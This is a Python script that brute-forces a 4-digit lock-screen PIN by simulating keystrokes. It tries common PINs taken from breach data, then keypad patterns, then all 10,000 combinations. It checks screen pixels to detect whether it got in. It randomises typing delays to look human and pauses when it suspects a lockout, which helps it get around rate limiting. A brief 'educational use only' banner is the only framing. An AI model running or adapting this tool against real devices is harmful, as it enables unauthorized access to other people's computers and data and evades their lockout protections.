import time
import keyboard
import pyautogui
import random
from datetime import datetime
import os
import sys


class UltimatePINCracker:
    """
    Complete PIN cracking solution
    """

    def __init__(self, pin_length=4, verbose=True):
        self.pin_length = pin_length
        self.verbose = verbose
        self.attempts = 0
        self.start_time = None
        self.log_file = "cracker_log.txt"

        # Create log file
        with open(self.log_file, 'w') as f:
            f.write(f"=== PIN Cracker Log ===\n")
            f.write(f"Started: {datetime.now()}\n")
            f.write(f"Target PIN Length: {pin_length}\n\n")

    def log(self, message):
        """Log messages to file and console"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        full_msg = f"[{timestamp}] {message}"

        if self.verbose:
            print(full_msg)

        with open(self.log_file, 'a') as f:
            f.write(full_msg + "\n")

    def type_pin(self, pin):
        """Type a PIN like a human"""
        pin_str = str(pin).zfill(self.pin_length)

        # Human-like typing
        for i, digit in enumerate(pin_str):
            # Varying delays between keys
            delay = random.uniform(0.08, 0.25)

            keyboard.press(digit)
            time.sleep(delay)
            keyboard.release(digit)

            # Sometimes hesitate between digits
            if random.random() < 0.05:  # 5% chance
                time.sleep(random.uniform(0.2, 0.5))

        # Pause before Enter
        time.sleep(random.uniform(0.1, 0.3))
        keyboard.press('enter')
        time.sleep(random.uniform(0.05, 0.15))
        keyboard.release('enter')

        return pin_str

    def check_success(self):
        """Check if we cracked the PIN"""
        # Screenshot approach
        screenshot = pyautogui.screenshot()

        # Check multiple regions
        # You'd adjust these coordinates for your system
        regions = [
            (500, 300),  # Middle-left
            (800, 400),  # Middle-right
            (600, 200),  # Top-center
        ]

        locked_pixels = 0
        for x, y in regions:
            try:
                pixel = screenshot.getpixel((x, y))
                # Check if pixel is from lock screen
                # Windows lock screen is typically blue/dark
                if sum(pixel) < 300:  # Dark colors
                    locked_pixels += 1
            except:
                pass

        # If most pixels are bright, we're on the desktop
        return locked_pixels <= 1

    def attack_phase_1(self):
        """Try common PINs first"""
        self.log("\n=== PHASE 1: Common PINs ===")

        # Most common 4-digit PINs from breach data
        common_pins = [
            '1234', '0000', '1111', '2580', '0852',
            '5555', '4567', '9876', '4321', '1212',
            '1990', '2000', '2020', '1985', '1995',
        ]

        for pin in common_pins:
            self.attempts += 1
            self.log(f"Trying common PIN: {pin}")

            self.type_pin(pin)
            time.sleep(0.5)

            if self.check_success():
                return pin

        return None

    def attack_phase_2(self):
        """Try patterns and variations"""
        self.log("\n=== PHASE 2: Pattern PINs ===")

        patterns = []

        # 1. Keyboard patterns
        patterns.extend([
            '1478', '2580', '3690', '1590',
            '1485', '2585', '3695',
        ])

        # 2. Repeating patterns
        for d in range(10):
            patterns.append(str(d) * 4)
            patterns.append(str(d) + str(d + 1) + str(d) + str(d + 1))

        # 3. Incremental patterns
        patterns.extend([
            '1234', '2345', '3456', '4567', '5678', '6789',
            '9876', '8765', '7654', '6543', '5432', '4321',
        ])

        for pin in patterns:
            self.attempts += 1
            self.log(f"Trying pattern PIN: {pin}")

            self.type_pin(pin)
            time.sleep(0.5)

            if self.check_success():
                return pin

        return None

    def attack_phase_3(self):
        """Full brute force with intelligent lockout handling"""
        self.log("\n=== PHASE 3: Brute Force ===")

        total_pins = 10 ** self.pin_length
        consecutive_failures = 0
        max_failures_before_pause = 5

        for pin in range(total_pins):
            self.attempts += 1

            # Show progress
            if self.attempts % 100 == 0:
                progress = (self.attempts / total_pins) * 100
                self.log(f"Progress: {progress:.1f}% ({self.attempts} attempts)")

            pin_str = str(pin).zfill(self.pin_length)
            self.type_pin(pin_str)
            time.sleep(0.5)

            if self.check_success():
                return pin_str

            consecutive_failures += 1

            # If we're failing, there might be a lockout
            if consecutive_failures >= max_failures_before_pause:
                self.log("Multiple failures - possible lockout detected")
                pause_time = random.randint(30, 120)  # 30-120 seconds
                self.log(f"Pausing for {pause_time} seconds...")
                time.sleep(pause_time)
                consecutive_failures = 0

        return None

    def run_full_attack(self):
        """Execute all attack phases"""
        self.start_time = datetime.now()
        self.log(f"Starting attack on {self.pin_length}-digit PIN")
        self.log("=" * 50)

        # Try smart attacks first
        result = self.attack_phase_1()
        if result:
            self.log(f"\n*** SUCCESS! PIN found: {result} ***")
            self.log(f"Attempts: {self.attempts}")
            self.log(f"Time taken: {datetime.now() - self.start_time}")
            return result

        result = self.attack_phase_2()
        if result:
            self.log(f"\n*** SUCCESS! PIN found: {result} ***")
            self.log(f"Attempts: {self.attempts}")
            self.log(f"Time taken: {datetime.now() - self.start_time}")
            return result

        # Fall back to brute force
        result = self.attack_phase_3()
        if result:
            self.log(f"\n*** SUCCESS! PIN found: {result} ***")
            self.log(f"Attempts: {self.attempts}")
            self.log(f"Time taken: {datetime.now() - self.start_time}")
            return result

        self.log("\n*** FAILED: PIN not found ***")
        return None


# === RUN THE ATTACK ===
if __name__ == "__main__":
    # Warning and setup
    print("=" * 60)
    print(" PIN CRACKER - EDUCATIONAL USE ONLY")
    print("=" * 60)
    print("\nWARNING: This tool is for authorized lab use only!")
    print("Using this on unauthorized systems is ILLEGAL")
    print("\nMake sure you are in your lab VM!")
    print("\nStarting in 10 seconds...")

    # Countdown
    for i in range(10, 0, -1):
        print(f"{i}...")
        time.sleep(1)

    # Create and run the cracker
    cracker = UltimatePINCracker(pin_length=4, verbose=True)
    result = cracker.run_full_attack()

    if result:
        print(f"\n**DONE**PIN CRACKED: {result}")
        print(f"Total attempts: {cracker.attempts}")
        print(f"Time taken: {datetime.now() - cracker.start_time}")
    else:
        print("\n❌ PIN not found")

    print("\nCheck cracker_log.txt for detailed logs")
    input("\nPress Enter to exit...")